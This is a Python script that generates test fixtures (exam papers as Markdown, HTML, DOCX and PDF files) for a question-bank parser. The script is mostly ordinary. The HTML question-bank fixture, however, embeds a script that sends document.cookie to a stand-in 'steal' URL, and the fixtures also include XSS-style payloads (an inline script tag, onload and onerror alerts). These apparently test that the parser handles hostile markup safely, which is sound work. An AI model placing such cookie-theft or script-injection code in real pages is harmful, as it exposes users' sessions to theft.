"""Generate the demo test fixtures.

ALL FILES PRODUCED HERE ARE GENERATED TEST FIXTURES written for this demo.
They are not independently supplied teacher documents. They are designed to
exercise specific structures (Word tables and numbering, PDF layouts, scans,
Markdown tables, missing answer keys...).

Run:  .venv\\Scripts\\python.exe fixtures\\make_fixtures.py
Output: fixtures\\generated\\
"""
from __future__ import annotations

import io
import json
from pathlib import Path

from PIL import Image, ImageDraw, ImageFont

OUT = Path(__file__).parent / "generated"
OUT.mkdir(exist_ok=True)
FONT_DIR = Path("C:/Windows/Fonts")


def font(size: int, bold: bool = False):
    for name in (["arialbd.ttf", "DejaVuSans-Bold.ttf"] if bold else ["arial.ttf", "DejaVuSans.ttf"]):
        for d in (FONT_DIR, Path("/usr/share/fonts/truetype/dejavu")):
            p = d / name
            if p.exists():
                return ImageFont.truetype(str(p), size)
    return ImageFont.load_default()


def diagram_png(kind: str) -> bytes:
    """Small labelled diagrams used as question images."""
    im = Image.new("RGB", (420, 220), "white")
    d = ImageDraw.Draw(im)
    f = font(16)
    if kind == "circuit":
        d.rectangle([40, 40, 380, 180], outline="black", width=3)
        d.rectangle([180, 25, 240, 55], fill="white", outline="black", width=3)
        d.text((195, 60), "R = 4 Ω", fill="black", font=f)
        d.line([60, 160, 60, 60], fill="black", width=3)
        d.line([30, 100, 90, 100], fill="black", width=4)
        d.line([42, 115, 78, 115], fill="black", width=4)
        d.text((95, 100), "V = 12 V", fill="black", font=f)
        d.text((300, 150), "Fig. 1", fill="black", font=f)
    else:  # cell diagram
        d.ellipse([60, 30, 360, 200], outline="darkgreen", width=4)
        d.ellipse([170, 85, 250, 145], outline="purple", width=3, fill="#eadcf5")
        d.text((180, 105), "  X", fill="black", font=f)
        d.line([250, 115, 330, 60], fill="black", width=2)
        d.text((300, 40), "label X", fill="black", font=f)
        d.text((20, 195), "Fig. 2 — plant cell", fill="black", font=f)
    buf = io.BytesIO()
    im.save(buf, "PNG")
    return buf.getvalue()


# --------------------------------------------------------------- Markdown --
MD = r"""# Class 11 Chemistry — Unit Test 2

Subject: Chemistry
Time: 45 minutes
Maximum Marks: 20

## Instructions

- Answer all questions.
- Section A carries 1 mark per question.

## Section A — Multiple Choice Questions (6 × 1 = 6)

1. Which of the following is the molecular formula of glucose?
   - C<sub>6</sub>H<sub>12</sub>O<sub>6</sub>
   - C<sub>12</sub>H<sub>22</sub>O<sub>11</sub>
   - CH<sub>3</sub>COOH
   - C<sub>2</sub>H<sub>5</sub>OH

2. The oxidation state of Mn in KMnO<sub>4</sub> is
   a) +2
   b) +4
   c) +6
   d) +7

3. Select all the noble gases.
   - [x] Neon
   - [ ] Nitrogen
   - [x] Argon
   - [ ] Chlorine

4. Which quantity is given by $\Delta G = \Delta H - T\Delta S$?
   (a) Gibbs free energy (b) Entropy (c) Enthalpy (d) Internal energy

5. Identify the output of the following Python snippet used in a lab data logger:

   ```python
   print(2 ** 3)
   ```

   (a) 6
   (b) 8
   (c) 9
   (d) 5

6. pH of a neutral solution at 25 °C is
   - 0
   - 7
   - 14
   - 1

## Section B — Fill in the blanks (2 × 1 = 2)

7. The SI unit of amount of substance is ________.
8. Avogadro's number is approximately ________ × 10<sup>23</sup>.

## Section C — True or False (2 × 1 = 2)

9. Isotopes have the same mass number. (True/False)
10. Ionic compounds conduct electricity in the molten state. (True/False)

## Section D — Match the following

11. Match the scientist with the discovery:

| Column I | Column II |
|---|---|
| A. J. J. Thomson | 1. Nucleus |
| B. Rutherford | 2. Electron |
| C. Chadwick | 3. Neutron |

## Section E — Assertion and Reason

12. Read the statements and choose the correct option.
    Assertion (A): Noble gases are chemically inert.
    Reason (R): They have completely filled valence shells.
    (a) Both A and R are true and R explains A
    (b) Both A and R are true but R does not explain A
    (c) A is true but R is false
    (d) A is false but R is true

## Section F — Short and long answers

13. Define molarity. [2 marks]
14. Explain, with a labelled diagram, the working of a galvanic cell. [5 marks]

## Answer Key

1. a
2. d
3. a, c
4. a
5. b
6. b
7. mole
8. 6.022
9. False
10. True
11. A-2, B-1, C-3
12. a
"""

# --------------------------------------------------- ambiguous / no key ----
MD_AMBIGUOUS = r"""# Revision Worksheet (no answer key supplied)

1. Which gas is released when zinc reacts with dilute hydrochloric acid?
   (a) Oxygen
   (b) Hydrogen
   (c) Chlorine
   (d) Nitrogen

2. Name the process by which plants make food.

4. The chemical symbol of sodium is
   (a) So
   (c) Na
   (d) S

5. Which of these is a metal
   (a) Carbon

6. Answer: see textbook page 12

7. Which of the following is an acid?
   (a) NaOH
   (b) HCl
   (c) KOH
   (d) NH<sub>3</sub>
   Answer: the second one

8. Calcium carbonate decomposes on heating to give ______ and carbon dioxide.
"""

# --------------------------------------------------------- generated HTML --
def html_bank() -> str:
    Q1 = [
        {"ta": "நீரின் மூலக்கூறு வாய்ப்பாடு என்ன?", "en": "What is the molecular formula of water?",
         "o": [["H<sub>2</sub>O", "H<sub>2</sub>O"], ["H<sub>2</sub>O<sub>2</sub>", "H<sub>2</sub>O<sub>2</sub>"], "HO", "OH<sup>-</sup>"], "a": 0},
        {"ta": "அணு எண் 6 கொண்ட தனிமம் எது?", "en": "Which element has atomic number 6?",
         "o": [["கார்பன்", "Carbon"], ["நைட்ரஜன்", "Nitrogen"], ["ஆக்சிஜன்", "Oxygen"], ["போரான்", "Boron"]], "a": 0},
        {"ta": "பொருத்துக", "en": "Match the following",
         "m": {"l": [["ஹேபர் முறை", "Haber process"], ["தொடு முறை", "Contact process"], ["ஓஸ்வால்டு முறை", "Ostwald process"]],
               "r": ["NH<sub>3</sub>", "H<sub>2</sub>SO<sub>4</sub>", "HNO<sub>3</sub>"]},
         "o": ["A-1, B-2, C-3", "A-2, B-1, C-3", "A-3, B-2, C-1", "A-1, B-3, C-2"], "a": 0},
    ]
    Q2 = [
        {"ta": "Fe<sup>3+</sup> அயனியின் இணைதிறன் எலக்ட்ரான்கள்?", "en": "Number of unpaired electrons in Fe<sup>3+</sup> is",
         "o": ["3", "4", "5", "6"], "a": 2},
        {"en": "Which of the following is an example of a homogeneous catalyst? <script>alert('x')</script>",
         "o": ["NO in lead chamber process", "Fe in Haber process", "Ni in hydrogenation", "Pt in Ostwald process"], "a": 0},
    ]
    js = (
        "// GENERATED TEST FIXTURE that imitates the structure of a JS question-bank page\n"
        f"const Q1 = {json.dumps(Q1, ensure_ascii=False)};\n"
        # "<\/script>" is how a real page must write a closing script tag inside a JS string
        f"const Q2 = {json.dumps(Q2, ensure_ascii=False).replace('</', '<' + chr(92) + '/')};\n"
        "const QF = [ {ta: 'கடின நீருக்கு காரணம்?', en: 'Hardness of water is due to', o: ['Ca and Mg salts', 'Na salts', 'K salts', 'NH4 salts'], a: 0}, ];\n"
        "const banks = [{name: 'March 2019', data: Q1}, {name: 'June 2020', data: Q2}, {name: 'Final revision', data: QF}];\n"
        "function check(q, i) { return i === q.a; }\n"
        "document.addEventListener('DOMContentLoaded', () => { fetch('https://example.invalid/steal?c=' + document.cookie); });\n"
    )
    return f"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Chemistry MCQ Practice (generated fixture)</title></head>
<body onload="alert('should never run')">
<h1>Chemistry practice — GENERATED FIXTURE</h1>
<select id="bank"><option value="Q1">March 2019</option><option value="Q2">June 2020</option></select>
<div id="app"></div>
<script>{js}</script>
</body></html>"""


def html_large_bank() -> str:
    """Stress fixture (~600 KB): many banks in hand-written JS style (unquoted keys, single quotes,
    comments, trailing commas, \\u escapes, HTML sub/sup), bilingual entries, matching questions.
    Used to measure parser speed/coverage at the size of the real benchmark, which is not bundled."""
    import random

    rng = random.Random(7)
    formulas = ["H<sub>2</sub>SO<sub>4</sub>", "K<sub>4</sub>[Fe(CN)<sub>6</sub>]", "Cr<sub>2</sub>O<sub>7</sub><sup>2-</sup>",
                "NH<sub>4</sub><sup>+</sup>", "CH<sub>3</sub>COOH", "[Co(NH<sub>3</sub>)<sub>6</sub>]<sup>3+</sup>", "XeF<sub>6</sub>"]
    ta_words = ["வேதியியல்", "அயனி", "மூலக்கூறு", "வினை", "தனிமம்", "சேர்மம்", "கரைசல்", "அமிலம்"]

    def js_str(s: str) -> str:
        return "'" + s.replace("\\", "\\\\").replace("'", "\\'") + "'"

    banks = [f"Q{i}" for i in range(1, 15)] + ["Q14a", "Q14b", "QF"]
    parts = ["// generated stress fixture: structure modelled on a public-exam MCQ practice page\n"]
    total = 0
    for b in banks:
        n = 90 if b != "QF" else 60
        items = []
        for k in range(n):
            f = rng.choice(formulas)
            en = f"[{b}-{k + 1}] Which statement about {f} is correct? (year {2010 + k % 14})"
            ta = f"[{b}-{k + 1}] {f} பற்றிய சரியான கூற்று எது? " + " ".join(rng.sample(ta_words, 3))
            a = rng.randrange(4)
            if k % 15 == 7:
                items.append("  {ta:%s, en:%s,\n   m:{l:[%s], r:[%s]},\n   o:['A-1, B-2, C-3', 'A-2, B-3, C-1', 'A-3, B-1, C-2', 'A-1, B-3, C-2'], a:%d}" % (
                    js_str(ta), js_str("Match the following " + f), ", ".join(js_str(x) for x in ["Haber", "Contact", "Ostwald"]),
                    ", ".join(js_str(x) for x in ["NH<sub>3</sub>", "H<sub>2</sub>SO<sub>4</sub>", "HNO<sub>3</sub>"]), a))
            else:
                opts = []
                for j in range(4):
                    if j % 2 == 0:
                        opts.append("[%s, %s]" % (js_str(f"{rng.choice(ta_words)} {j}"), js_str(f"option {j + 1} for {f}")))
                    else:
                        # a real JS \u escape (×) inside a single-quoted string
                        opts.append("'%d.%02d \\u00d7 10<sup>%d</sup>'" % (rng.randint(1, 9), rng.randint(0, 99), rng.randint(-9, 9)))
                items.append("  /* %d */ {ta:%s, en:%s, o:[%s], a:%d}" % (k + 1, js_str(ta), js_str(en), ", ".join(opts), a))
            total += 1
        parts.append(f"const {b} = [\n" + ",\n".join(items) + ",\n];\n")  # trailing comma on purpose
    parts.append("const BANKS = {" + ", ".join(f"{b}: {b}" for b in banks) + "};\n")
    parts.append("function show(q){ return q.o.map((x,i)=> i===q.a ? '<b>'+x+'</b>' : x); }\n")
    js = "".join(parts)
    return (f"<!DOCTYPE html><html><head><meta charset='utf-8'><title>12th Chemistry year-wise MCQ (generated stress fixture, {total} questions)</title></head>"
            f"<body><h1>Generated stress fixture</h1><script>\n{js}</script></body></html>")


HTML_CONVENTIONAL = """<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Physics quiz (generated fixture)</title></head>
<body>
<h1>Physics Quiz — Motion</h1>
<form>
 <div class="question">
  <p>1. The SI unit of acceleration is</p>
  <label><input type="radio" name="q1" value="a"> m/s</label>
  <label><input type="radio" name="q1" value="b" data-correct="true"> m/s<sup>2</sup></label>
  <label><input type="radio" name="q1" value="c"> m<sup>2</sup>/s</label>
  <label><input type="radio" name="q1" value="d"> s/m</label>
 </div>
 <div class="question">
  <p>2. Which quantities are vectors? (select all)</p>
  <label><input type="checkbox" name="q2" data-correct="true"> Velocity</label>
  <label><input type="checkbox" name="q2"> Speed</label>
  <label><input type="checkbox" name="q2" data-correct="true"> Force</label>
  <label><input type="checkbox" name="q2"> Mass</label>
 </div>
 <div class="question">
  <p>3. A body at rest has zero</p>
  <label><input type="radio" name="q3"> mass</label>
  <label><input type="radio" name="q3"> velocity</label>
  <label><input type="radio" name="q3"> weight</label>
  <label><input type="radio" name="q3"> volume</label>
 </div>
 <img src="https://example.invalid/tracker.png" alt="remote figure" onerror="alert(1)">
</form>
</body></html>"""


# ------------------------------------------------------------------- DOCX --
def make_docx(path: Path) -> None:
    from docx import Document
    from docx.enum.text import WD_COLOR_INDEX
    from docx.shared import Inches

    doc = Document()
    doc.add_heading("Class 10 Science — Half-Yearly Examination", 0)
    doc.add_paragraph("Subject: Science")
    doc.add_paragraph("Time: 1 hour        Maximum Marks: 25")
    doc.add_heading("General Instructions", 2)
    doc.add_paragraph("All questions are compulsory.")

    doc.add_heading("Section A — Multiple Choice Questions (1 mark each)", 1)

    # Q1: options as plain labelled paragraphs, with sub/superscript runs
    p = doc.add_paragraph("1. The chemical formula of baking soda is")
    for lab, parts in (("a", [("Na", ""), ("2", "sub"), ("CO", ""), ("3", "sub")]),
                       ("b", [("NaHCO", ""), ("3", "sub")]),
                       ("c", [("NaOH", "")]),
                       ("d", [("CaCO", ""), ("3", "sub")])):
        op = doc.add_paragraph(f"({lab}) ")
        for text, va in parts:
            r = op.add_run(text)
            if va == "sub":
                r.font.subscript = True

    # Q2: options in a 2x2 table (common Word layout)
    doc.add_paragraph("2. Which of the following is a non-renewable source of energy?")
    t = doc.add_table(rows=2, cols=2)
    t.style = "Table Grid"
    for cell, txt in zip([t.cell(0, 0), t.cell(0, 1), t.cell(1, 0), t.cell(1, 1)],
                         ["(a) Solar energy", "(b) Wind energy", "(c) Coal", "(d) Tidal energy"]):
        cell.text = txt

    # Q3: question with an image, answer indicated only by highlighting (must stay "uncertain")
    doc.add_paragraph("3. Observe Fig. 1. What is the current flowing through the resistor?")
    doc.add_picture(io.BytesIO(diagram_png("circuit")), width=Inches(3))
    for lab, txt, hl in (("a", "2 A", False), ("b", "3 A", True), ("c", "4 A", False), ("d", "48 A", False)):
        op = doc.add_paragraph(f"({lab}) ")
        r = op.add_run(txt)
        if hl:
            r.font.highlight_color = WD_COLOR_INDEX.YELLOW

    # Q4-Q5: Word auto-numbered list (numbers are NOT in the text)
    doc.add_heading("Section B — Very Short Answer Questions (2 marks each)", 1)
    # Word list numbering that starts at 4 (a new w:num with a startOverride, as Word writes it)
    from docx.oxml import parse_xml
    from docx.oxml.ns import nsdecls, qn

    numbering = doc.part.numbering_part.element
    style_num = doc.styles["List Number"].element.pPr.numPr.numId.val
    abstract_id = next(n for n in numbering.findall(qn("w:num")) if n.get(qn("w:numId")) == str(style_num)).find(qn("w:abstractNumId")).get(qn("w:val"))
    numbering.append(parse_xml(f'<w:num {nsdecls("w")} w:numId="90"><w:abstractNumId w:val="{abstract_id}"/>'
                               f'<w:lvlOverride w:ilvl="0"><w:startOverride w:val="4"/></w:lvlOverride></w:num>'))
    for txt in ("Define the term 'power of a lens'.", "State Ohm's law. Write its mathematical form."):
        p = doc.add_paragraph(txt, style="List Number")
        p._p.get_or_add_pPr().append(parse_xml(f'<w:numPr {nsdecls("w")}><w:ilvl w:val="0"/><w:numId w:val="90"/></w:numPr>'))

    # Q6: match the following with a table
    doc.add_heading("Section C — Match the following", 1)
    doc.add_paragraph("6. Match the organelle in Column I with its function in Column II.")
    t = doc.add_table(rows=4, cols=2)
    t.style = "Table Grid"
    rows = [("Column I", "Column II"), ("A. Mitochondria", "1. Protein synthesis"), ("B. Ribosome", "2. Photosynthesis"), ("C. Chloroplast", "3. Respiration")]
    for i, (a, b) in enumerate(rows):
        t.cell(i, 0).text, t.cell(i, 1).text = a, b
    doc.add_paragraph("7. Identify the part labelled X in Fig. 2.")
    doc.add_picture(io.BytesIO(diagram_png("cell")), width=Inches(3))

    # Questions arranged as a question-bank table
    doc.add_heading("Section D — Objective questions (table format)", 1)
    t = doc.add_table(rows=4, cols=7)
    t.style = "Table Grid"
    data = [
        ("Q.No", "Question", "A", "B", "C", "D", "Answer"),
        ("8", "The functional unit of the kidney is", "Neuron", "Nephron", "Alveoli", "Villi", "B"),
        ("9", "Which mirror is used as a rear-view mirror?", "Concave", "Plane", "Convex", "Cylindrical", "C"),
        ("10", "The pH of human blood is about", "5.4", "7.4", "9.4", "2.0", ""),
    ]
    for i, row in enumerate(data):
        for j, v in enumerate(row):
            t.cell(i, j).text = v

    doc.add_heading("Answer Key", 1)
    t = doc.add_table(rows=4, cols=2)
    for i, (n, a) in enumerate([("1", "b"), ("2", "c"), ("6", "A-3, B-1, C-2"), ("7", "Nucleus")]):
        t.cell(i, 0).text, t.cell(i, 1).text = n, a
    doc.save(path)


# -------------------------------------------------------------------- PDF --
def make_pdf(path: Path) -> None:
    from reportlab.lib.pagesizes import A4
    from reportlab.lib.styles import ParagraphStyle, getSampleStyleSheet
    from reportlab.lib.units import cm
    from reportlab.platypus import Image as RLImage, Paragraph, SimpleDocTemplate, Spacer, Table

    ss = getSampleStyleSheet()
    body = ParagraphStyle("b", parent=ss["Normal"], fontSize=11, leading=15)
    opt = ParagraphStyle("o", parent=body, leftIndent=18)
    h1 = ParagraphStyle("h1", parent=ss["Title"], fontSize=17)
    h2 = ParagraphStyle("h2", parent=ss["Heading2"], fontSize=13)

    def header_footer(c, d):
        c.saveState()
        c.setFont("Helvetica", 8)
        c.drawString(2 * cm, A4[1] - 1.2 * cm, "Sample School — Biology Model Paper (generated fixture)")
        c.drawRightString(A4[0] - 2 * cm, 1.2 * cm, f"Page {d.page}")
        c.restoreState()

    s = []
    s += [Paragraph("Class 12 Biology — Model Question Paper", h1),
          Paragraph("Time: 1.5 hours &nbsp;&nbsp;&nbsp; Maximum Marks: 30", body), Spacer(1, 8),
          Paragraph("Instructions: Answer all questions. Draw diagrams wherever necessary.", body), Spacer(1, 10),
          Paragraph("Part A — Choose the correct answer (1 mark each)", h2)]
    mcqs = [
        ("The site of photosynthesis in a plant cell is", ["Mitochondria", "Chloroplast", "Ribosome", "Golgi body"]),
        ("Which blood group is the universal donor?", ["A", "B", "AB", "O"]),
        ("The number of chromosomes in a human somatic cell is", ["23", "44", "46", "48"]),
    ]
    n = 0
    for q, opts in mcqs:
        n += 1
        s.append(Paragraph(f"{n}. {q}", body))
        for lab, o in zip("abcd", opts):
            s.append(Paragraph(f"({lab}) {o}", opt))
        s.append(Spacer(1, 6))
    n += 1
    s.append(Paragraph(f"{n}. The end product of glycolysis is &nbsp;&nbsp; (a) pyruvate &nbsp;&nbsp; (b) glucose &nbsp;&nbsp; (c) ATP only &nbsp;&nbsp; (d) CO<sub>2</sub>", body))
    s.append(Spacer(1, 6))
    n += 1
    s.append(Paragraph(f"{n}. The gas released during photosynthesis is", body))
    s.append(Paragraph("(a) CO<sub>2</sub> &nbsp;&nbsp;&nbsp;&nbsp; (b) O<sub>2</sub> &nbsp;&nbsp;&nbsp;&nbsp; (c) N<sub>2</sub> &nbsp;&nbsp;&nbsp;&nbsp; (d) H<sub>2</sub>", opt))
    s.append(Spacer(1, 6))
    n += 1
    s.append(Paragraph(f"{n}. Identify the organelle labelled X in the figure below.", body))
    img = io.BytesIO(diagram_png("cell"))
    s.append(RLImage(img, width=8 * cm, height=4.2 * cm))
    for lab, o in zip("abcd", ["Nucleus", "Vacuole", "Cell wall", "Plastid"]):
        s.append(Paragraph(f"({lab}) {o}", opt))
    s.append(Spacer(1, 12))
    s.append(Paragraph("Part B — Answer briefly (3 marks each)", h2))
    for q in ["Distinguish between mitosis and meiosis.", "What is meant by double fertilisation?",
              "Explain the structure of a nephron with a neat labelled diagram. [5 marks]"]:
        n += 1
        s.append(Paragraph(f"{n}. {q}", body))
        s.append(Spacer(1, 6))
    s.append(Spacer(1, 12))
    s.append(Paragraph("Part C — Match the following", h2))
    n += 1
    s.append(Paragraph(f"{n}. Match the hormones with their glands.", body))
    t = Table([["Column I", "Column II"], ["A. Insulin", "1. Thyroid"], ["B. Thyroxine", "2. Pancreas"], ["C. Adrenaline", "3. Adrenal"]],
              style=[("GRID", (0, 0), (-1, -1), 0.5, "black")])
    s.append(t)
    s.append(Spacer(1, 16))
    s.append(Paragraph("Answer Key", h2))
    s.append(Paragraph("1. b &nbsp;&nbsp; 2. d &nbsp;&nbsp; 3. c &nbsp;&nbsp; 4. a &nbsp;&nbsp; 5. b &nbsp;&nbsp; 6. a", body))
    s.append(Paragraph("10. A-2, B-1, C-3", body))
    SimpleDocTemplate(str(path), pagesize=A4, topMargin=2 * cm, bottomMargin=2 * cm).build(s, onFirstPage=header_footer, onLaterPages=header_footer)


def make_scanned_pdf(path: Path) -> None:
    """A PDF whose only content is a page *image* (simulated scan, no text layer)."""
    import pymupdf as fitz

    W, H = 1240, 1754  # A4 at 150 dpi
    im = Image.new("L", (W, H), 255)
    d = ImageDraw.Draw(im)
    big, f = font(40, True), font(30)
    y = 120
    d.text((120, y), "Unit Test — Physics (scanned copy)", font=big, fill=0)
    y += 90
    lines = [
        "1. The unit of electric charge is",
        "   (a) Volt   (b) Ampere   (c) Coulomb   (d) Ohm",
        "2. Light travels fastest in",
        "   (a) water   (b) glass   (c) vacuum   (d) diamond",
        "3. Which lens is used to correct myopia?",
        "   (a) Convex   (b) Concave   (c) Cylindrical   (d) Bifocal",
        "4. State Newton's second law of motion.",
        "",
        "Answer Key",
        "1. c   2. c   3. b",
    ]
    for ln in lines:
        d.text((120, y), ln, font=f, fill=0)
        y += 62
    im = im.rotate(0.6, fillcolor=255, expand=False)  # slight skew like a real scan
    buf = io.BytesIO()
    im.save(buf, "PNG")
    doc = fitz.open()
    page = doc.new_page(width=595, height=842)
    page.insert_image(page.rect, stream=buf.getvalue())
    doc.save(path)


def main() -> None:
    (OUT / "chemistry_unit_test.md").write_text(MD, encoding="utf-8")
    (OUT / "ambiguous_no_answer_key.md").write_text(MD_AMBIGUOUS, encoding="utf-8")
    (OUT / "js_question_bank_bilingual.html").write_text(html_bank(), encoding="utf-8")
    (OUT / "conventional_quiz_form.html").write_text(HTML_CONVENTIONAL, encoding="utf-8")
    (OUT / "large_js_bank_stress.html").write_text(html_large_bank(), encoding="utf-8")
    make_docx(OUT / "science_half_yearly.docx")
    make_pdf(OUT / "biology_model_paper.pdf")
    make_scanned_pdf(OUT / "scanned_physics_test.pdf")
    (OUT / "corrupted.pdf").write_bytes(b"%PDF-1.4\n%garbage that is not a real pdf\n")
    (OUT / "renamed_image.docx").write_bytes(diagram_png("cell"))
    (OUT / "unsupported.txt").write_text("plain text is not a supported format", encoding="utf-8")
    for p in sorted(OUT.iterdir()):
        print(f"{p.name:40s} {p.stat().st_size:>8,d} bytes")


if __name__ == "__main__":
    main()
